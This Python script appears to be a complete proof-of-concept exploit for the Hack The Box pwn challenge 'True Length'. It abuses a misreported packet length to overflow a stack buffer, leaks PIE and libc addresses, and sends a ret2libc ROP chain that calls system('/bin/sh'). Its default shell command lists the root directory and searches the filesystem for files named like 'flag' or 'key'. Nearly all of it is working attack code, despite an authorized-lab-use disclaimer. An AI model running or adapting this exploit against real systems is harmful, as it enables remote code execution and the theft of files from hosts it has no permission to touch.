#!/usr/bin/env python3
"""
PoC for Hack The Box True Length (pwn, Medium).

The relay stores the first 256 bytes of a packet but reports the true length.
"Normalize" then memcpy()s that reported length from the 256-byte global packet
buffer into a 128-byte stack buffer, giving a stack overflow with 256 controllable
bytes and a leaked PIE/libc pointer pair.

Usage
-----
  python3 poc.py --host TARGET --port PORT

The target address and flag are intentionally not included. The target flag is
printed to stdout; do not publish captured output.

Offset assumptions:
  - binary main offset 0x17f0 (from _start's __libc_start_main argument)
  - remote libc puts offset 0x87cc0 (provided libc.so.6)
  - libc pop rdi; ret 0x10c08d, ret 0x2882f, system 0x58750, /bin/sh 0x1cb42f
  - the remote chain adds an extra ret before system() for stack alignment

Authorized lab use only. Only run against Hack The Box spawns or systems you
own or have explicit permission to test.
"""

import argparse
import re
import socket
import struct
import sys
import time

p64 = lambda x: struct.pack("<Q", x)
u64 = lambda x: struct.unpack("<Q", x)[0]

MAIN_OFFSET = 0x17F0
PUTS_OFFSET = 0x87CC0          # provided libc.so.6
RET = 0x2882F
POP_RDI = 0x10C08D
SYSTEM = 0x58750
BIN_SH = 0x1CB42F


class Conn:
    def __init__(self, host, port, timeout=5.0):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.s.settimeout(timeout)
        self.buf = b""

    def recv_some(self, timeout=0.5):
        self.s.settimeout(timeout)
        try:
            chunk = self.s.recv(4096)
        except socket.timeout:
            return b""
        if not chunk:
            raise EOFError("connection closed")
        self.buf += chunk
        return chunk

    def recv_until(self, marker, timeout=5.0):
        end = time.time() + timeout
        while marker not in self.buf:
            if time.time() > end:
                raise TimeoutError(f"waiting for {marker!r}; buffer={self.buf[-200:]!r}")
            self.recv_some(0.25)
        idx = self.buf.index(marker) + len(marker)
        out, self.buf = self.buf[:idx], self.buf[idx:]
        return out

    def send(self, data):
        self.s.sendall(data)


def get_leak(c):
    c.send(b"1\n")
    c.recv_until(b"packet hex> ")
    packet = b"A" * 256 + b"B" * 256
    c.send(packet.hex().encode() + b"\n")
    c.recv_until(b"preview follows\n")
    # the 512 leaked bytes may already be in the receive buffer; keep the tail
    leak = c.buf[:512]
    c.buf = c.buf[512:]
    while len(leak) < 512:
        chunk = c.recv_some(0.5)
        if not chunk:
            break
        leak += chunk
    if len(leak) < 512:
        raise RuntimeError(f"short leak: {len(leak)} bytes")
    pie = u64(leak[256:264])
    libc = u64(leak[264:272])
    c.recv_until(b"preview complete\n")
    c.recv_until(b"> ")
    return pie, libc


def build_payload(libc_base):
    chain = b"A" * 136
    chain += p64(libc_base + POP_RDI)
    chain += p64(libc_base + BIN_SH)
    chain += p64(libc_base + RET)          # stack alignment for system()
    chain += p64(libc_base + SYSTEM)
    chain += p64(libc_base + RET)
    chain += b"B" * (256 - len(chain))
    assert len(chain) == 256
    return chain + b"C" * 256


def main():
    parser = argparse.ArgumentParser(description="Exploit True Length (authorized lab use only)")
    parser.add_argument("--host", required=True, help="target host")
    parser.add_argument("--port", type=int, required=True, help="target port")
    parser.add_argument("--cmd", default="echo REMOTE_PWNED; id; pwd; ls -la /; cat /flag 2>/dev/null; find / -maxdepth 4 -type f \\( -iname '*flag*' -o -iname '*key*' \\) 2>/dev/null")
    args = parser.parse_args()

    c = Conn(args.host, args.port)
    banner = c.recv_until(b"> ")
    print("[*] banner:", banner.splitlines()[-1][:80])

    pie, libc = get_leak(c)
    pie_base = pie - MAIN_OFFSET
    libc_base = libc - PUTS_OFFSET
    print(f"[*] leak  pie={pie:#x} libc={libc:#x}")
    print(f"[*] base   pie={pie_base:#x} libc={libc_base:#x}")
    if pie_base & 0xFFF or libc_base & 0xFFF:
        print("[!] unaligned base; offset assumptions may be wrong", file=sys.stderr)
        return 1

    payload = build_payload(libc_base)
    c.send(b"2\n")
    c.recv_until(b"packet hex> ")
    c.send(payload.hex().encode() + b"\n")
    time.sleep(1.5)

    c.send(args.cmd.encode() + b"\n")
    time.sleep(3.0)
    out = b""
    end = time.time() + 4
    while time.time() < end:
        try:
            chunk = c.recv_some(0.5)
        except EOFError:
            break
        if chunk:
            out += chunk
    print("[*] output:")
    print(out.decode(errors="replace"))
    match = re.search(rb"HTB\{[^}\r\n]+\}", out)
    if match:
        print("[+] flag:", match.group(0).decode())
        return 0
    print("[-] no HTB flag found in output", file=sys.stderr)
    return 2


if __name__ == "__main__":
    raise SystemExit(main())